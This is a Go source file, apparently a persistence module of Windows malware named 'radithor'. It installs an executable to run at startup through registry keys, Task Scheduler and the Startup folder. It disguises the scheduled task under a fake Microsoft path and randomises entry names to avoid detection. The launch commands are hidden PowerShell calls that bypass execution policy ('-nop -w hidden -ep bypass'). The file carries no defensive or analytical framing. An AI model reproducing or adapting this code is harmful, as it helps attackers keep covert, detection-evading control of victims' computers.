package persistence

import (
	"crypto/sha256"
	"encoding/hex"
	"fmt"
	"math/rand"
	"strings"

	"radithor/core"
	"radithor/store"

	"shared/config"
)

const ( // the random names needs to be tracked so we can delete them
	_PERSISTENCE_NAME_REG       uint8 = 0
	_PERSISTENCE_NAME_SCHEDULER uint8 = 1
	_PERSISTENCE_NAME_STARTUP   uint8 = 2
)

var cachedPersistenceNames = make(map[uint8]string, 3)

var InstallForAds = false

func Persist(filePath string) {
	if filePath == "" {
		filePath = store.ExecPath
	}

	if config.GetConfigAny[bool](store.REGISTRY) {
		err := AddToRegistry(filePath)
		if err != nil {
			core.LogWarning("[Persist] failed to add to reg - %v", err)
		}
	}

	if config.GetConfigAny[bool](store.TASK_SCHEDULER) {
		err := AddToScheduler(filePath)
		if err != nil {
			core.LogWarning("[Persist] failed to add to scheduler - %v", err)
		}
	}

	if config.GetConfigAny[bool](store.STARTUP_FOLDER) {
		err := AddToStartupFolder(filePath)
		if err != nil {
			core.LogWarning("[Persist] failed to add to startup folder - %v", err)
		}
	}
}

func Unpersist() bool { // did it have any errors?
	var errored bool

	err := RemoveFromRegistry()
	if err != nil {
		errored = true
		core.LogWarning("[Unpersist] failed to remove from reg - %v", err)
	}

	err = RemoveFromScheduler()
	if err != nil {
		errored = true
		core.LogWarning("[Unpersist] failed to remove from scheduler - %v", err)
	}

	err = RemoveFromStartupFolder()
	if err != nil {
		errored = true
		core.LogWarning("[Unpersist] failed to remove from startup folder - %v", err)
	}

	return errored
}

func getPersistenceName(nameCode uint8) string {
	name, found := cachedPersistenceNames[nameCode]
	if found {
		return name
	}

	persistenceName := config.GetConfigString(store.PERSISTENCE_NAME)
	if strings.Contains(persistenceName, ";") {
		names := strings.Split(persistenceName, ";")
		persistenceName = names[rand.Intn(len(names))]
	}

	if config.GetConfigAny[bool](store.RANDOMIZE_PERSISTENCE_NAMES) {
		toHash := make([]byte, 0, len(store.DeviceFingerprint)+1)
		toHash = append(toHash, store.DeviceFingerprint[:]...)
		toHash = append(toHash, nameCode)

		hash := sha256.Sum224(toHash)
		persistenceName = hex.EncodeToString(hash[:])[:7]
	}

	regName := config.GetConfigString(store.REGISTRY_NAME)
	schedulerName := config.GetConfigString(store.TASK_SCHEDULER_NAME)
	startupName := config.GetConfigString(store.STARTUP_FOLDER_NAME)

	if regName != "" && nameCode == _PERSISTENCE_NAME_REG {
		persistenceName = regName
	}

	if schedulerName != "" && nameCode == _PERSISTENCE_NAME_SCHEDULER {
		persistenceName = schedulerName
	}

	if startupName != "" && nameCode == _PERSISTENCE_NAME_STARTUP {
		persistenceName = startupName
	}

	if nameCode == _PERSISTENCE_NAME_STARTUP {
		persistenceName = fmt.Sprintf("%s.lnk", persistenceName)
	}

	if nameCode == _PERSISTENCE_NAME_SCHEDULER && !strings.HasPrefix(persistenceName, "\\") {
		// todo, randomize
		persistenceName = fmt.Sprintf("\\Microsoft\\Windows\\DeviceDirectoryClient\\%s.lnk", persistenceName)
	}

	cachedPersistenceNames[nameCode] = persistenceName

	return persistenceName
}

func getPersistenceCommand(_ uint8, filePath string) string {
	if InstallForAds {
		return fmt.Sprintf(
			"powershell -nop -w hidden -ep bypass -c \"Invoke-CimMethod Win32_Process -name Create @{CommandLine='%s'}\"",
			filePath,
		)
	}

	return fmt.Sprintf(
		"powershell -nop -w hidden -ep bypass -c \"& '%s'\"",
		filePath,
	)
}
